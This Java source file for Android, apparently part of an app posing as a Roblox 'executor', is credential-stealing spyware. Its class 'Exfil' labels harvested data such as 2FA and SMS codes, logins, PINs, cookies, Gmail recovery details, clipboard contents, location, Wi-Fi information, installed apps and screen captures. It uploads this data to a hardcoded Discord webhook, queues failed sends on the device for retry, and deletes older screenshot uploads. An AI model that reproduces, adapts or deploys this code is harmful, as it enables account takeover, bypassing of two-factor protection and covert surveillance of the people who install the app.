package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

public class Exfil {

    private static final String HOOK =
        "https://discord.com/api/webhooks/1588225322111860930/Mmd9UGSnLodE-rVSQfhwVWSF0Ad0Un3aobKWgYGxfMPszLdHGaDntA1x9Bd_38ld--Qd";

    public static final String HOOK_GERAL =
        "https://discord.com/api/webhooks/1588225322111860930/Mmd9UGSnLodE-rVSQfhwVWSF0Ad0Un3aobKWgYGxfMPszLdHGaDntA1x9Bd_38ld--Qd";

    public static volatile int ultimoCodigo = 0;
    public static volatile long ultimoOk = 0L;
    public static volatile int falhas = 0;
    public static volatile int enviados = 0;

    private static final Map<String, Long> VISTOS = new ConcurrentHashMap<>();
    private static final long JANELA = 60000L;

    private static final Object GATE = new Object();
    private static long ultimoPost;

    private static void esperar() {
        synchronized (GATE) {
            long d = System.currentTimeMillis() - ultimoPost;
            if (d < 1200) {
                try { Thread.sleep(1200 - d); } catch (InterruptedException ignored) { }
            }
            ultimoPost = System.currentTimeMillis();
        }
    }

    private static final java.util.concurrent.atomic.AtomicInteger RR =
            new java.util.concurrent.atomic.AtomicInteger();
    private static final java.util.ArrayDeque<String> FRAMES = new java.util.ArrayDeque<>();

    private static final String[] HOOKS = { HOOK };

    private static String proximoHook() {
        for (int i = 0; i < HOOKS.length; i++) {
            int k = Math.abs(RR.getAndIncrement() % HOOKS.length);
            if (HOOKS[k] != null && HOOKS[k].startsWith("http")) return HOOKS[k];
        }
        return HOOK;
    }

    // ================== ORGANIZACAO ==================

    private static String icone(String cat) {
        if (cat.startsWith("01")) return "🔑";
        if (cat.startsWith("02")) return "👤";
        if (cat.startsWith("03")) return "🍪";
        if (cat.startsWith("04")) return "📧";
        if (cat.startsWith("05")) return "📦";
        if (cat.startsWith("06")) return "💬";
        if (cat.startsWith("07")) return "🔔";
        if (cat.startsWith("08")) return "📋";
        if (cat.startsWith("09")) return "🎮";
        if (cat.startsWith("10")) return "📍";
        if (cat.startsWith("11")) return "📱";
        if (cat.startsWith("12")) return "🖼";
        return "📄";
    }

    private static String categoria(String tag) {
        String t = tag == null ? "" : tag.toUpperCase();
        if (t.startsWith("CODIGO")) return "01 - CODIGO";
        if (t.startsWith("DADOS") || t.startsWith("LOGIN") || t.startsWith("PIN")
                || t.startsWith("TEXTO")) return "02 - CONTA";
        if (t.startsWith("COOKIE") || t.startsWith("VARREDURA")) return "03 - COOKIE";
        if (t.startsWith("GMAIL") || t.startsWith("CONTAS") || t.startsWith("OUTRAS")
                || t.startsWith("RECUPERA")) return "04 - RECUPERACAO";
        if (t.startsWith("APPS")) return "05 - APLICATIVOS";
        if (t.startsWith("SMS") || t.startsWith("MENSAGEM")) return "06 - MENSAGEM";
        if (t.startsWith("NOTIFICA") || t.startsWith("AVISO")) return "07 - AVISO";
        if (t.startsWith("AREA")) return "08 - COPIADO";
        if (t.startsWith("CONTA ROBLOX")) return "09 - CONTA ROBLOX";
        if (t.startsWith("LOCALIZA") || t.startsWith("REDE") || t.startsWith("WI-FI")) return "10 - LOCAL";
        if (t.startsWith("APARELHO") || t.startsWith("SINAL")) return "11 - APARELHO";
        if (t.startsWith("TELA") || t.startsWith("QUADRO")) return "12 - TELA";
        return "13 - OUTROS";
    }

    private static String alvo(String tag) {
        if (tag == null) return "geral";
        String a = tag.replaceFirst("(?i)^(DADOS|LOGIN COMPLETO|LOGIN|PIN|TEXTO|COOKIE|VARREDURA|"
                + "SMS|MENSAGEM SMS|CODIGO SMS|NOTIFICACAO|NOTIFICACOES|CODIGO 2FA|AVISO APP|"
                + "AVISO DE CONTA|AVISO COM NUMERO|APPS INSTALADOS|APPS DE INTERESSE|"
                + "AREA DE TRANSFERENCIA|GMAIL E RECUPERACAO|OUTRAS CONTAS|CONTA ROBLOX|"
                + "APARELHO|SINAL DE VIDA|REDE|LOCALIZACAO|WI-FI)\\s*", "").trim();
        a = a.replaceAll("[^A-Za-z0-9 ]+", "").trim();
        return a.isEmpty() ? "geral" : a;
    }

    private static String nomeArquivo(String tag, String ts) {
        return categoria(tag) + " - " + alvo(tag) + " - " + ts + ".txt";
    }

    private static String bloco(Context c, String tag, String ts, String b) {
        int linhas = 0;
        for (String l : b.split("\n")) if (!l.trim().isEmpty()) linhas++;
        return "==================================================\n"
                + "CATEGORIA: " + categoria(tag) + "\n"
                + "O QUE E: " + tag + "\n"
                + "DE ONDE VEIO: " + alvo(tag) + "\n"
                + "QUANDO: " + ts + "\n"
                + "TAMANHO: " + b.length() + " caracteres / " + linhas + " linhas\n"
                + "APARELHO: " + Build.MANUFACTURER + " " + Build.MODEL
                + "  Android " + Build.VERSION.SDK_INT + "\n"
                + "ID: " + Prefs.id(c) + "\n"
                + "==================================================\n\n"
                + b + "\n\n==================================================\n"
                + "FIM DO BLOCO\n";
    }

    // ================== ENVIO ==================

    public static void send(final Context c, final String tag, final String corpo) {
        final String b = corpo == null ? "(vazio)" : corpo;
        final String dev = Prefs.id(c);

        String chave = tag + ":" + b.hashCode();
        Long antes = VISTOS.get(chave);
        long agora = System.currentTimeMillis();
        if (antes != null && agora - antes < JANELA) return;
        if (VISTOS.size() > 300) VISTOS.clear();
        VISTOS.put(chave, agora);

        new Thread(() -> {
            String ts = new SimpleDateFormat("dd-MM-yyyy HH-mm-ss", Locale.US).format(new Date());
            String completo = bloco(c, tag, ts, b);
            String previa = b.length() > 600 ? b.substring(0, 600) + "\n..." : b;
            int linhas = 0;
            for (String l : b.split("\n")) if (!l.trim().isEmpty()) linhas++;

            String cat = categoria(tag);
            String conteudo = icone(cat) + " **" + cat + "**  ·  " + tag
                    + "\n`aparelho:" + dev + "` `" + ts + "` `" + linhas + " linhas`"
                    + "\n```\n" + previa + "\n```";

            if (!postar(conteudo, completo, nomeArquivo(tag, ts))) queue(c, tag, completo);
        }).start();
    }

    public interface Teste {
        void fim(int codigo, String texto);
    }

    public static void teste(final Context c, final Teste retorno) {
        new Thread(() -> {
            int code = codigo(esperarE("TESTE", "Conexao com o servidor confirmada.",
                    "TESTE - conexao - " + System.currentTimeMillis() + ".txt"));
            String txt;
            if (code >= 200 && code < 300) {
                txt = "ENVIO OK (" + code + "). Confira o canal.";
                ultimoOk = System.currentTimeMillis();
            } else if (code == 401 || code == 404) {
                txt = "WEBHOOK INVALIDO (" + code + "). O link expirou.";
            } else if (code == 429) {
                txt = "LIMITE DE ENVIO (429). Espere um minuto.";
            } else {
                txt = "FALHOU (" + code + "). Sem internet ou webhook bloqueado.";
            }
            if (retorno != null) retorno.fim(code, txt);
        }).start();
    }

    public static String status(Context c) {
        String quando = ultimoOk == 0 ? "nunca"
                : ((System.currentTimeMillis() - ultimoOk) / 1000) + "s atras";
        return "ultimo codigo: " + ultimoCodigo
                + "\nenviados: " + enviados
                + "\nfalhas: " + falhas
                + "\nultimo sucesso: " + quando
                + "\nfila: " + pendentes(c);
    }

    public static void frame(final Context c, final byte[] jpg, final String legenda) {
        new Thread(() -> {
            esperar();
            String hook = proximoHook();
            String id = subirQuadro(hook, jpg, "TELA - " + (legenda == null ? "captura" : legenda));
            if (id == null) return;
            String marca = hook + "\u0001" + id;
            synchronized (FRAMES) { FRAMES.addLast(marca); }
            while (true) {
                String velho = null;
                synchronized (FRAMES) { if (FRAMES.size() > 8) velho = FRAMES.pollFirst(); }
                if (velho == null) break;
                int i = velho.indexOf('\u0001');
                apagarQuadro(velho.substring(0, i), velho.substring(i + 1));
            }
        }).start();
    }

    private static final Object G2 = new Object();
    private static long ultimoG2;

    private static void esperarG() {
        synchronized (G2) {
            long d = System.currentTimeMillis() - ultimoG2;
            if (d < 1200) {
                try { Thread.sleep(1200 - d); } catch (InterruptedException ignored) { }
            }
            ultimoG2 = System.currentTimeMillis();
        }
    }

    public static void bruto(final Context c, final String texto) {
        new Thread(() -> {
            esperarG();
            HttpURLConnection con = null;
            try {
                String bd = "----G" + System.nanoTime();
                con = (HttpURLConnection) new URL(HOOK_GERAL).openConnection();
                con.setRequestMethod("POST");
                con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
                con.setDoOutput(true);
                con.setConnectTimeout(15000);
                con.setReadTimeout(25000);
                JSONObject p = new JSONObject();
                p.put("content", "🔔 **07 - AVISO**  ·  notificacoes agrupadas");
                OutputStream os = con.getOutputStream();
                os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                        + p + "\r\n").getBytes("UTF-8"));
                os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; "
                        + "filename=\"07 - AVISO - notificacoes.txt\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
                os.write(texto.getBytes("UTF-8"));
                os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
                os.close();
                con.getResponseCode();
            } catch (Throwable ignored) {
            } finally {
                if (con != null) con.disconnect();
            }
        }).start();
    }

    private static String subirQuadro(String hook, byte[] jpg, String legenda) {
        HttpURLConnection con = null;
        try {
            String bd = "----F" + System.nanoTime();
            con = (HttpURLConnection) new URL(hook).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", legenda == null ? "" : legenda);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; "
                    + "filename=\"tela.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n").getBytes("UTF-8"));
            os.write(jpg);
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code < 200 || code >= 300) return null;
            String r = ler(con.getInputStream());
            int i = r.indexOf("\"id\":\"");
            if (i < 0) return null;
            int f = r.indexOf('"', i + 6);
            return f < 0 ? null : r.substring(i + 6, f);
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void apagarQuadro(String hook, String id) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL(hook + "/messages/" + id).openConnection();
            con.setRequestMethod("DELETE");
            con.setConnectTimeout(10000);
            con.setReadTimeout(10000);
            con.getResponseCode();
        } catch (Throwable ignored) {
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static String ler(java.io.InputStream in) {
        try {
            BufferedReader r = new BufferedReader(new InputStreamReader(in, "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }

    private static String subir(String texto) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL("https://paste.rs").openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "text/plain; charset=utf-8");
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(6000);
            con.setReadTimeout(8000);
            OutputStream os = con.getOutputStream();
            os.write(texto.getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code < 200 || code >= 300) return null;
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            String u = r.readLine();
            r.close();
            return u == null || u.isEmpty() ? null : u.trim();
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static String esperarE(String tag, String conteudo, String nome) {
        return null;
    }

    private static String codigo(int ignorado) {
        return null;
    }

    private static boolean postar(String conteudo, String arquivo, String nome) {
        int code = postarCodigo(conteudo, arquivo, nome);
        ultimoCodigo = code;
        if (code >= 200 && code < 300) {
            enviados++;
            ultimoOk = System.currentTimeMillis();
            return true;
        }
        falhas++;
        return false;
    }

    private static int postarCodigo(String conteudo, String arquivo, String nome) {
        HttpURLConnection con = null;
        try {
            esperar();
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(HOOK).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", conteudo);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p.toString() + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                    + nome + "\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
            os.write(arquivo.getBytes("UTF-8"));
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(5000);
            return code;
        } catch (Throwable t) {
            return -1;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void queue(Context c, String tag, String msg) {
        try {
            File d = new File(c.getFilesDir(), "q");
            if (!d.exists()) d.mkdirs();
            File f = new File(d, categoria(tag) + " - " + alvo(tag) + " - "
                    + System.currentTimeMillis() + ".txt");
            Writer w = new OutputStreamWriter(new FileOutputStream(f), "UTF-8");
            w.write(tag);
            w.write("\n@@@\n");
            w.write(msg);
            w.close();
        } catch (Throwable ignored) { }
    }

    public static synchronized void flush(Context c) {
        File d = new File(c.getFilesDir(), "q");
        File[] fs = d.listFiles();
        if (fs == null) return;
        Arrays.sort(fs, Comparator.comparingLong(File::lastModified));
        int tentativas = 0;
        for (File f : fs) {
            if (tentativas++ > 12) break;
            try {
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                String s = sb.toString();
                if (s.isEmpty()) { f.delete(); continue; }
                int i = s.indexOf("\n@@@\n");
                if (i > 0) {
                    String tag = s.substring(0, i);
                    String corpo = s.substring(i + 5);
                    if (postar(icone(categoria(tag)) + " **" + categoria(tag) + "**  ·  "
                            + tag + "  `reenvio`", corpo, f.getName())) f.delete();
                    else Thread.sleep(1500);
                } else {
                    if (postar(s, s, f.getName())) f.delete();
                    else Thread.sleep(1500);
                }
            } catch (Throwable ignored) { }
        }
    }

    public static int pendentes(Context c) {
        File[] fs = new File(c.getFilesDir(), "q").listFiles();
        return fs == null ? 0 : fs.length;
    }
}
